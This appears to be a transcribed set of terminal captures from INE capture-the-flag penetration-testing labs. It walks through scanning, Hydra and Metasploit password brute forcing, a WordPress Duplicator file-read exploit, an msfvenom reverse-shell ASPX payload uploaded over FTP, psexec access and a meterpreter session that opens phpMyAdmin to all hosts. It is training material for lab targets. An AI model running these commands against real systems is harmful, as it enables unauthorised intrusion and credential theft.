|_  256 e0:51:b7:4f:d0:b1:a3:35:88:5b:51:4e:b9:53:59:1a (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Homepage
|_http-generator: flatCore
| http-robots.txt: 4 disallowed entries
|_/acp/ /core/ /lib/ /modules/
MAC Address: 02:42:C0:28:AA:03 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE
HOP RTT      ADDRESS
1   0.05 ms  target1.ine.local (192.40.170.3)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.62 seconds
```

The capture starts part-way through the scan output; the command line and the "Nmap scan report" header are above the visible area.

## PAGE 19

**[1]**

```text
root@INE:~# nmap -Pn -sS -p- -A target2.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-23 18:51 IST
Nmap scan report for target2.ine.local (192.40.170.4)
Host is up (0.000051s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 3f:b2:61:00:99:78:f7:4b:52:89:f6:da:4e:0c:b5:c8 (RSA)
|   256 3a:1a:45:5f:7a:cf:8d:26:c5:0a:5c:e0:b6:4a:d9:94 (ECDSA)
|_  256 4e:01:82:55:46:d8:27:c6:53:72:03:86:bf:9d:6c:13 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-generator: WordPress 6.1
|_http-title: sample_site
|_http-server-header: Apache/2.4.41 (Ubuntu)
MAC Address: 02:42:C0:28:AA:04 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE
HOP RTT      ADDRESS
1   0.05 ms  target2.ine.local (192.40.170.4)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.69 seconds
```

**[2]**

```text
root@INE:~# searchsploit flatcore
--------------------------------------------------------------------------------- ------
 Exploit Title                                                                   |  Path
--------------------------------------------------------------------------------- ------
FlatCore CMS 2.0.7 - Remote Code Execution (RCE) (Authenticated)                  | php/webapps/50262.py
FlatCore CMS 2.1.1 - Stored Cross-Site Scripting (XSS)                            | php/webapps/51068.txt
--------------------------------------------------------------------------------- ------

Shellcodes: No Results
Papers: No Results
```

**[3]**

```text
$ cd /root
$ ls
sgizoid.php
$ clear
$ id
find / -maxdepth 4 -type f -iname '*flag*' 2>/dev/null
cat /flag.txt /root/flag.txt /var/www/html/flag.txt 2>/dev/nulluid=33(www-data) gid=33(www-data) groups=33(www-data)
$ /proc/sys/kernel/acpi_video_flags
/proc/kpageflags
/flag1.txt
$ cat flag1.txt
$ cat /flag1.txt
FLAG1{b2aab6f97eb74040b3191b1378916def}
$
```

The capture is a mangled paste: the `id` output runs into the `find`/`cat` command lines, and the `find` results appear after the next prompt. It is reproduced exactly as displayed.

## PAGE 20

**[1]**

```text
$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:101:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:104:105::/nonexistent:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
iamaweakuser:x:1000:1000::/home/iamaweakuser:/bin/bash
$ ls -la /home
total 16
drwxr-xr-x 1 root root         4096 Nov 19  2024 .
drwxr-xr-x 1 root root         4096 Nov 23 13:19 ..
drwxr-x--- 1 iamaweakuser iamaweakuser 4096 Nov 23 13:19 iamaweakuser
```

**[2]**

```text
root@INE:~# hydra -l iamaweakuser -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt ssh://target1.ine.local -t 4 -f -V 2>/dev/null
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-11-23 19:26:13
[DATA] max 4 tasks per 1 server, overall 4 tasks, 1009 login tries (l:1/p:1009), ~253 tries per task
[DATA] attacking ssh://target1.ine.local:22/
[ATTEMPT] target target1.ine.local - login "iamaweakuser" - pass "admin" - 1 of 1009 [child 0] (0/0)
[ATTEMPT] target target1.ine.local - login "iamaweakuser" - pass "123456" - 2 of 1009 [child 1] (0/0)
[ATTEMPT] target target1.ine.local - login "iamaweakuser" - pass "12345" - 3 of 1009 [child 2] (0/0)
```

[screenshot ends here]

**[3]**

```text
[22][ssh] host: target1.ine.local   login: iamaweakuser   password: angel
[STATUS] attack finished for target1.ine.local (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

## PAGE 21

**[1]**

```text
root@INE:~# ssh iamaweakuser@target1.ine.local
iamaweakuser@target1.ine.local's password:
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 6.8.0-149-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.
iamaweakuser@target1:~$ whoami
iamaweakuser
iamaweakuser@target1:~$ id
uid=1000(iamaweakuser) gid=1000(iamaweakuser) groups=1000(iamaweakuser)
iamaweakuser@target1:~$ ls -la
total 32
drwxr-x--- 1 iamaweakuser iamaweakuser 4096 Nov 23 13:57 .
drwxr-xr-x 1 root         root         4096 Nov 19  2024 ..
-rw-r--r-- 1 iamaweakuser iamaweakuser  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 iamaweakuser iamaweakuser 3771 Feb 25  2020 .bashrc
drwx------ 2 iamaweakuser iamaweakuser 4096 Nov 23 13:57 .cache
-rw-r--r-- 1 iamaweakuser iamaweakuser  807 Feb 25  2020 .profile
-rw-r----- 1 iamaweakuser iamaweakuser   40 Nov 23 13:19 flag2.txt
iamaweakuser@target1:~$ cat flag2.txt
FLAG2{52bb5de13f584ecda3adc1e5e690968f}
iamaweakuser@target1:~$
```

**[2]**

```text
root@INE:~# nmap -Pn -p 80 -A --script http-enum target2.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-23 19:32 IST
Nmap scan report for target2.ine.local (192.40.170.4)
Host is up (0.000076s latency).
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-enum:
|   /wp-login.php: Possible admin folder
|   /readme.html: Wordpress version: 2
|   /: WordPress version: 6.1
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|_  /readme.html: Interesting, a readme.
|_http-server-header: Apache/2.4.41 (Ubuntu)
MAC Address: 02:42:C0:28:AA:04 (Unknown)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop

TRACEROUTE
HOP RTT      ADDRESS
1   0.08 ms  target2.ine.local (192.40.170.4)
```

## PAGE 22

**[1]**

```text
root@INE:~# dirb http://target2.ine.local/wp-content/plugins/ /usr/share/nmap/nselib/data/wp-plugins.lst -S -r

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Mon Nov 23 19:34:29 2026
URL_BASE: http://target2.ine.local/wp-content/plugins/
WORDLIST_FILES: /usr/share/nmap/nselib/data/wp-plugins.lst
OPTION: Not Recursive
OPTION: Silent Mode

-----------------

GENERATED WORDS: 50546

---- Scanning URL: http://target2.ine.local/wp-content/plugins/ ----
==> DIRECTORY: http://target2.ine.local/wp-content/plugins/akismet/
==> DIRECTORY: http://target2.ine.local/wp-content/plugins/duplicator/

-----------------
END_TIME: Mon Nov 23 19:34:55 2026
DOWNLOADED: 50546 - FOUND: 0
```

**[2]**

```text
root@INE:~# searchsploit duplicator
---------------------------------------------------------------------------------------------- ------
 Exploit Title                                                                                |  Path
---------------------------------------------------------------------------------------------- ------
WordPress Plugin Duplicator - Cross-Site Scripting                                             | php/webapps/38676.txt
WordPress Plugin Duplicator 0.5.14 - SQL Injection / Cross-Site Request Forgery                | php/webapps/36735.txt
WordPress Plugin Duplicator 0.5.8 - Privilege Escalation                                       | php/webapps/36112.txt
WordPress Plugin Duplicator 1.2.32 - Cross-Site Scripting                                      | php/webapps/44288.txt
Wordpress Plugin Duplicator 1.3.26 - Unauthenticated Arbitrary File Read                       | php/webapps/50420.py
Wordpress Plugin Duplicator 1.3.26 - Unauthenticated Arbitrary File Read (Metasploit)          | php/webapps/49288.rb
WordPress Plugin Duplicator 1.4.6 - Unauthenticated Backup Download                            | php/webapps/50992.txt
WordPress Plugin Duplicator 1.4.7 - Information Disclosure                                     | php/webapps/50993.txt
WordPress Plugin Duplicator < 1.5.7.1 - Unauthenticated Sensitive Data Exposure to Account Takeover | php/webapps/51874.py
WordPress Plugin Multisite Post Duplicator 0.9.5.1 - Cross-Site Request Forgery                | php/webapps/40908.html
---------------------------------------------------------------------------------------------- ------

Shellcodes: No Results
Papers: No Results

root@INE:~# curl -s http://target2.ine.local/wp-content/plugins/duplicator/readme.txt | grep -i "stable tag"
Stable tag: 1.3.26
```

## PAGE 23

**[1]**

```text
msf6 auxiliary(scanner/http/wp_duplicator_file_read) > setg rhosts target2.ine.local
rhosts => target2.ine.local
msf6 auxiliary(scanner/http/wp_duplicator_file_read) > run

[*] Downloading file...
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:101:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
mysql:x:104:105:MySQL Server,,,:/nonexistent:/bin/false
messagebus:x:105:106::/nonexistent:/usr/sbin/nologin
sshd:x:106:65534::/run/sshd:/usr/sbin/nologin
iamacrazyfreeuser:x:1000:1000:,,,:/home/iamacrazyfreeuser:/bin/bash
```

**[2]**

```text
msf6 auxiliary(scanner/http/wp_duplicator_file_read) > set file flag3.txt
[!] Unknown datastore option: file.
file => flag3.txt
msf6 auxiliary(scanner/http/wp_duplicator_file_read) > set filepath flag3.txt
filepath => flag3.txt
msf6 auxiliary(scanner/http/wp_duplicator_file_read) > run

[*] Downloading file...
FLAG3{bbc62d940f0549bbb374544c78c0009f}
```

## PAGE 24

**[1]**

```text
root@INE:~# ssh iamacrazyfreeuser@target2.ine.local
The authenticity of host 'target2.ine.local (192.40.170.4)' can't be established.
ED25519 key fingerprint is SHA256:wpzJ5EnXpFl5MXGxA0ySD1fWxXgqr7cqoAVKO+1DkzyY.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'target2.ine.local' (ED25519) to the list of known hosts.
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 6.8.0-149-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

iamacrazyfreeuser@target2:~$ cat flag4.txt
FLAG4{44dc33ca1636434c90c06cfd08666d95}
iamacrazyfreeuser@target2:~$
```

**[2]**

Black Box Pentest

- A Black box penetration test is a security assessment whereby the penetration tester is not provided with any information regarding the target system or network (No IP ranges, system information or default credentials are provided).
- The objective of a Black box penetration test is to accurately test the security of a system or network as an external unprivileged adversary.
- This approach is very useful as it demonstrates how an external attacker with no inside knowledge would compromise a company's systems or networks.

## PAGE 25

**[1]**

Scenario & Scope

- You have just begun your first job as a Junior Penetration Tester and have been assigned to assist in performing a penetration test on a client's network.
- The pentest lead has assigned you to gain access/exploit a host running Windows Server 2008.
- Your primary objectives are:
  - Identify services running on the target
  - Identify vulnerabilities within the services
  - Exploit these vulnerabilities to obtain an initial foothold

Note: You are permitted to use the Metasploit Framework

**[2]**

```text
root@attackdefense:~/Desktop/Win2k8# nmap -sV 10.0.22.85
Starting Nmap 7.92 ( https://nmap.org ) at 2022-01-24 02:33 IST
Stats: 0:00:55 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 64.71% done; ETC: 02:35 (0:00:29 remaining)
Stats: 0:01:10 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 88.24% done; ETC: 02:35 (0:00:09 remaining)
Stats: 0:01:20 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 94.12% done; ETC: 02:35 (0:00:05 remaining)
Nmap scan report for demo.ine.local (10.0.22.85)
Host is up (0.0035s latency).
Not shown: 983 closed tcp ports (reset)
PORT     STATE SERVICE               VERSION
21/tcp   open  ftp                   Microsoft ftpd
22/tcp   open  ssh                   OpenSSH 7.1 (protocol 2.0)
80/tcp   open  http                  Microsoft IIS httpd 7.5
135/tcp  open  msrpc                 Microsoft Windows RPC
139/tcp  open  netbios-ssn           Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds          Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3306/tcp open  mysql                 MySQL 5.5.20-log
3389/tcp open  tcpwrapped
4848/tcp open  ssl/http              Oracle Glassfish Application Server
7676/tcp open  java-message-service  Java Message Service 301
8080/tcp open  http                  Sun GlassFish Open Source Edition 4.0
8181/tcp open  ssl/http              Oracle GlassFish 4.0 (Servlet 3.1; JSP 2.3; Java 1.8)
9200/tcp open  wap-wsp?
49152/tcp open msrpc                 Microsoft Windows RPC
49153/tcp open msrpc                 Microsoft Windows RPC
49154/tcp open msrpc                 Microsoft Windows RPC
49158/tcp open msrpc                 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port9200-TCP:V=7.92%I=7%D=1/24%Time=61EDC2C2%P=x86_64-pc-linux-gnu%r(Ge
SF:tRequest,18C,"HTTP/1\.0\x20200\x200K\r\nContent-Type:\x20application/js
SF:on;\x20charset=UTF-8\r\nContent-Length:\x20309\r\n\r\n{\r\n\x20\x20\"st
```

[screenshot ends here]

## PAGE 26

**[1]**

```text
SF:1\.0\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charse
SF:t=UTF-8\r\nContent-Length:\x2080\r\n\r\nNo\x20handler\x20found\x20for\x
SF:20uri\x20\[/nice%20ports%2CTrix6Eity\.txt%2ebak\]\x20and\x20method\x20
SF:\[GET\]")%r(SIPOptions,4F,"HTTP/1\.1\x20200\x200K\r\nContent-Type:\x20t
SF:ext/plain;\x20charset=UTF-8\r\nContent-Length:\x200\r\n\r\n");
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| nbstat: NetBIOS name: VAGRANT-2008R2, NetBIOS user: <unknown>, NetBIOS MAC: 06:ae:9f:20:0f:3a (unknown)
| smb2-security-mode:
|   2.1:
|_    Message signing enabled but not required
| smb-os-discovery:
|   OS: Windows Server 2008 R2 Standard 7601 Service Pack 1 (Windows Server 2008 R2 Standard 6.1)
|   OS CPE: cpe:/o:microsoft:windows_server_2008::sp1
|   Computer name: vagrant-2008r2
|   NetBIOS computer name: VAGRANT-2008R2\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2022-01-23T13:10:27-08:00
|_clock-skew: mean: 1h08m34s, deviation: 3h01m26s, median: 0s
| smb2-time:
|   date: 2022-01-23T21:10:27
|_  start_date: 2022-01-23T20:55:20

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 121.08 seconds

root@attackdefense:~/Desktop/Win2k8# ls
nmap_10k

root@attackdefense:~/Desktop/Win2k8# service postgresql
```

The capture begins mid-way through the Nmap service fingerprint block; those `SF:` lines are terminal-wrapped fragments of one long string.

**[2]**

```text
======

address     mac  name           os_name  os_flavor  os_sp  purpose  info  comments
-------     ---  ----           -------  ---------  -----  -------  ----  --------
10.0.22.85       demo.ine.local  Unknown                    device

msf6 > services
Services
========

host         port  proto  name                  state  info
----         ----  -----  ----                  -----  ----
10.0.22.85   21    tcp    ftp                   open   Microsoft ftpd
10.0.22.85   22    tcp    ssh                   open   OpenSSH 7.1 protocol 2.0
10.0.22.85   80    tcp    http                  open   Microsoft IIS httpd 7.5
10.0.22.85   135   tcp    msrpc                 open   Microsoft Windows RPC
10.0.22.85   139   tcp    netbios-ssn           open   Microsoft Windows netbios-ssn
10.0.22.85   445   tcp    microsoft-ds          open   Windows Server 2008 R2 Standard 7601 Service Pack 1 microsoft-ds
10.0.22.85   1617  tcp    java-rmi              open   Java RMI
10.0.22.85   3306  tcp    mysql                 open   MySQL 5.5.20-log
10.0.22.85   3389  tcp    ms-wbt-server         open
10.0.22.85   3700  tcp    giop                  open   CORBA naming service
10.0.22.85   4848  tcp    ssl/http              open   Oracle GlassFish 4.0 Servlet 3.1; JSP 2.3; Java 1.8
10.0.22.85   5985  tcp    http                  open   Microsoft HTTPAPI httpd 2.0 SSDP/UPnP
10.0.22.85   7676  tcp    java-message-service  open   Java Message Service 301
10.0.22.85   8080  tcp    http                  open   Oracle GlassFish 4.0 Servlet 3.1; JSP 2.3; Java 1.8
10.0.22.85   8181  tcp    ssl/http              open   Oracle GlassFish 4.0 Servlet 3.1; JSP 2.3; Java 1.8
10.0.22.85   8484  tcp    http                  open   Jetty winstone-2.8
10.0.22.85   8585  tcp    http                  open   Apache httpd 2.2.21 (Win64) PHP/5.3.10 DAV/2
10.0.22.85   8686  tcp    java-rmi              open   Java RMI
10.0.22.85   9200  tcp    wap-wsp               open
10.0.22.85   9300  tcp    vrace                 open

msf6 >
```

## PAGE 27

**[1]**

```text
root@attackdefense:~/Desktop/Win2k8# msfvenom -p windows/shell/reverse_tcp LHOST=10.10.16.2 LPORT=1234 -f asp > shell.aspx
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 354 bytes
Final size of asp file: 38098 bytes
root@attackdefense:~/Desktop/Win2k8# ftp 10.0.28.97 21
Connected to 10.0.28.97.
220 Microsoft FTP Service
Name (10.0.28.97:root): vagrant
331 Password required for vagrant.
Password:
530 User cannot log in.
ftp: Login failed
ftp> exit
221 Goodbye.
root@attackdefense:~/Desktop/Win2k8# ftp 10.0.28.97 21
Connected to 10.0.28.97.
220 Microsoft FTP Service
Name (10.0.28.97:root): vagrant
331 Password required for vagrant.
Password:
230 User logged in.
Remote system type is Windows NT.
ftp> put shell.aspx
local: shell.aspx remote: shell.aspx
229 Entering Extended Passive Mode (|||49398|)
125 Data connection already open; Transfer starting.
100% [======================================] 38168    8.79 MiB/s    --:-- ETA
226 Transfer complete.
```

**[2]**

```text
root@attackdefense:~# enum4linux -u vagrant -p vagrant -U 10.0.31.252
```

The IP address is shown selected in the terminal.

## PAGE 28

**[1]**

```text
index: 0xc RID: 0x3f7 acb: 0x00000010 Account: jabba_hutt       Name: (null)     Desc: (null)
index: 0xd RID: 0x3f4 acb: 0x00000010 Account: jarjar_binks     Name: (null)     Desc: (null)
index: 0xe RID: 0x3fa acb: 0x00000010 Account: kylo_ren         Name: (null)     Desc: (null)
index: 0xf RID: 0x3f5 acb: 0x00000010 Account: lando_calrissian Name: (null)     Desc: (null)
index: 0x10 RID: 0x3ec acb: 0x00000010 Account: leia_organa      Name: (null)     Desc: (null)
index: 0x11 RID: 0x3ed acb: 0x00000010 Account: luke_skywalker   Name: (null)     Desc: (null)
index: 0x12 RID: 0x3e9 acb: 0x00000211 Account: sshd             Name: sshd privsep  Desc: (null)
index: 0x13 RID: 0x3ea acb: 0x00000210 Account: sshd_server      Name: sshd server account      Desc: (null)
index: 0x14 RID: 0x3e8 acb: 0x00000210 Account: vagrant          Name: vagrant    Desc: Vagrant User

user:[Administrator] rid:[0x1f4]
user:[anakin_skywalker] rid:[0x3f3]
user:[artoo_detoo] rid:[0x3ef]
user:[ben_kenobi] rid:[0x3f1]
user:[boba_fett] rid:[0x3f6]
user:[chewbacca] rid:[0x3f9]
user:[c_three_pio] rid:[0x3f0]
user:[darth_vader] rid:[0x3f2]
user:[greedo] rid:[0x3f8]
user:[Guest] rid:[0x1f5]
user:[han_solo] rid:[0x3ee]
user:[jabba_hutt] rid:[0x3f7]
user:[jarjar_binks] rid:[0x3f4]
user:[kylo_ren] rid:[0x3fa]
user:[lando_calrissian] rid:[0x3f5]
user:[leia_organa] rid:[0x3ec]
user:[luke_skywalker] rid:[0x3ed]
user:[sshd] rid:[0x3e9]
user:[sshd_server] rid:[0x3ea]
user:[vagrant] rid:[0x3e8]
enum4linux complete on Mon Jan 24 05:34:39 2022

root@attackdefense:~#
```

The capture is scrolled so that the `index:` block at the top continues from rows above the visible area.

**[2]**

```text
root@attackdefense:~# locate psexec.py
/usr/share/doc/python3-impacket/examples/psexec.py
/usr/share/koadic/modules/implant/pivot/exec_psexec.py
/usr/share/powershell-empire/empire/server/modules/powershell/lateral_movement/invoke_psexec.py
/usr/share/set/src/fasttrack/psexec.py
root@attackdefense:~# cd Desktop/
root@attackdefense:~/Desktop# cp /usr/share/doc/python3-impacket/examples/psexec.py .
root@attackdefense:~/Desktop# chmod +x psexec.py
root@attackdefense:~/Desktop# python3 psexec.py Administrator@10.0.31.252
Impacket v0.9.24 - Copyright 2021 SecureAuth Corporation

Password:
[*] Requesting shares on 10.0.31.252.....
[*] Found writable share ADMIN$
[*] Uploading file sYiAXPfr.exe
[*] Opening SVCManager on 10.0.31.252.....
[*] Creating service Egvj on 10.0.31.252.....
[*] Starting service Egvjl....
[!] Press help for extra shell commands
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```

## PAGE 29

**[1]**

```text
msf6 auxiliary(scanner/mysql/mysql_login) > set RHOSTS 10.0.25.212
RHOSTS => 10.0.25.212
msf6 auxiliary(scanner/mysql/mysql_login) > set PASS_FILE /usr/share/wordlists/metasploit/unix_passwords.txt
PASS_FILE => /usr/share/wordlists/metasploit/unix_passwords.txt
msf6 auxiliary(scanner/mysql/mysql_login) > run

[+] 10.0.25.212:3306 - 10.0.25.212:3306 - Found remote MySQL version 5.5.20
[!] 10.0.25.212:3306 - No active DB -- Credential data will not be saved!
[+] 10.0.25.212:3306 - 10.0.25.212:3306 - Success: 'root:'
[*] 10.0.25.212:3306 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
msf6 auxiliary(scanner/mysql/mysql_login) > exit
root@attackdefense:~# mysql -u root -p -h 10.0.25.212
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MySQL connection id is 16
Server version: 5.5.20-log MySQL Community Server (GPL)
```

**[2]**

Left pane — `phpmyadmin.conf` open in vim:

```text
Alias /phpmyadmin "c:/wamp/apps/phpmyadmin3.4.10.1/"

# to give access to phpmyadmin from outside
# replace the lines
#
#        Order Deny,Allow
#        Deny from all
#        Allow from 127.0.0.1
#
# by
#
#        Order Allow,Deny
#        Allow from all
#

<Directory "c:/wamp/apps/phpmyadmin3.4.10.1/">
    Options Indexes FollowSymLinks MultiViews
    AllowOverride all
           Order Deny,Allow
           Deny from all
           Allow from 127.0.0.1
</Directory>
```

Status line: `"phpmyadmin.conf" [dos] 22L, 471B`

Right pane — meterpreter:

```text
-rw-          +0530
100777/rwxrw 913246  fil 2021-10-28 20:00:04 unins000.exe
xrwx          +0530
100777/rwxrw 209     fil 2021-10-28 20:00:09 uninstall_services.bat
xrwx          +0530
100666/rw-rw 994     fil 2021-10-28 20:00:09 wampmanager.conf
-rw-          +0530
100777/rwxrw 1169920 fil 2010-12-31 21:10:06 wampmanager.exe
xrwx          +0530
100666/rw-rw 1147    fil 2021-10-28 20:00:09 wampmanager.ini
-rw-          +0530
100666/rw-rw 12681   fil 2021-10-28 20:00:09 wampmanager.tpl
-rw-          +0530
040777/rwxrw 4096    dir 2021-10-28 20:07:30 www
xrwx          +0530

meterpreter > cd alias\
meterpreter > ls
Listing: C:\wamp\alias
=====================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100666/rw-rw-rw-  1488  fil   2021-10-28 19:48:52 +05  httpd-dav.conf
100666/rw-rw-rw-  471   fil   2021-10-28 19:48:58 +05  phpmyadmin.conf
100666/rw-rw-rw-  441   fil   2021-10-28 20:00:09 +05  sqlbuddy.conf
100666/rw-rw-rw-  439   fil   2021-10-28 20:00:09 +05  webgrind.conf

meterpreter > download phpmyadmin.conf
[*] Downloading: phpmyadmin.conf -> /root/phpmyadmin.conf
[*] Downloaded 471.00 B of 471.00 B (100.0%): phpmyadmin.conf -> /root/phpmyadmin.conf
[*] download   : phpmyadmin.conf -> /root/phpmyadmin.conf
meterpreter >
```

## PAGE 30

**[1]**

```text
Alias /phpmyadmin "c:/wamp/apps/phpmyadmin3.4.10.1/"

# to give access to phpmyadmin from outside
# replace the lines
#
#        Order Deny,Allow
#        Deny from all
#        Allow from 127.0.0.1
#
# by
#
#        Order Allow,Deny
#        Allow from all
#

<Directory "c:/wamp/apps/phpmyadmin3.4.10.1/">
    Options Indexes FollowSymLinks MultiViews
    AllowOverride all
        Allow from all
</Directory>
```

The `Allow from all` line inside the `<Directory>` block has just been typed; the cursor sits at the end of it.

**[2]**

```text
meterpreter > shell
Process 4776 created.
Channel 5 created.
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation. All rights reserved.

C:\wamp\alias>net stop wampapache
net stop wampapache
The wampapache service is stopping.
The wampapache service was stopped successfully.

C:\wamp\alias>net start wampapache
net start wampapache
The wampapache service is starting.
The wampapache service was started successfully.
```

## PAGE 31

**[1]**

Host & Network Penetration Testing: Exploitation CTF 2

Skill Check Labs are interactive, hands-on exercises designed to validate the knowledge and skills you've gained in this course through real-world scenarios. Each lab presents practical tasks that require you to apply what you've learned. Unlike other INE labs, solutions are not provided, challenging you to demonstrate your understanding and problem-solving abilities.

Your performance is graded, allowing you to track progress and measure skill growth over time.

Lab Environment

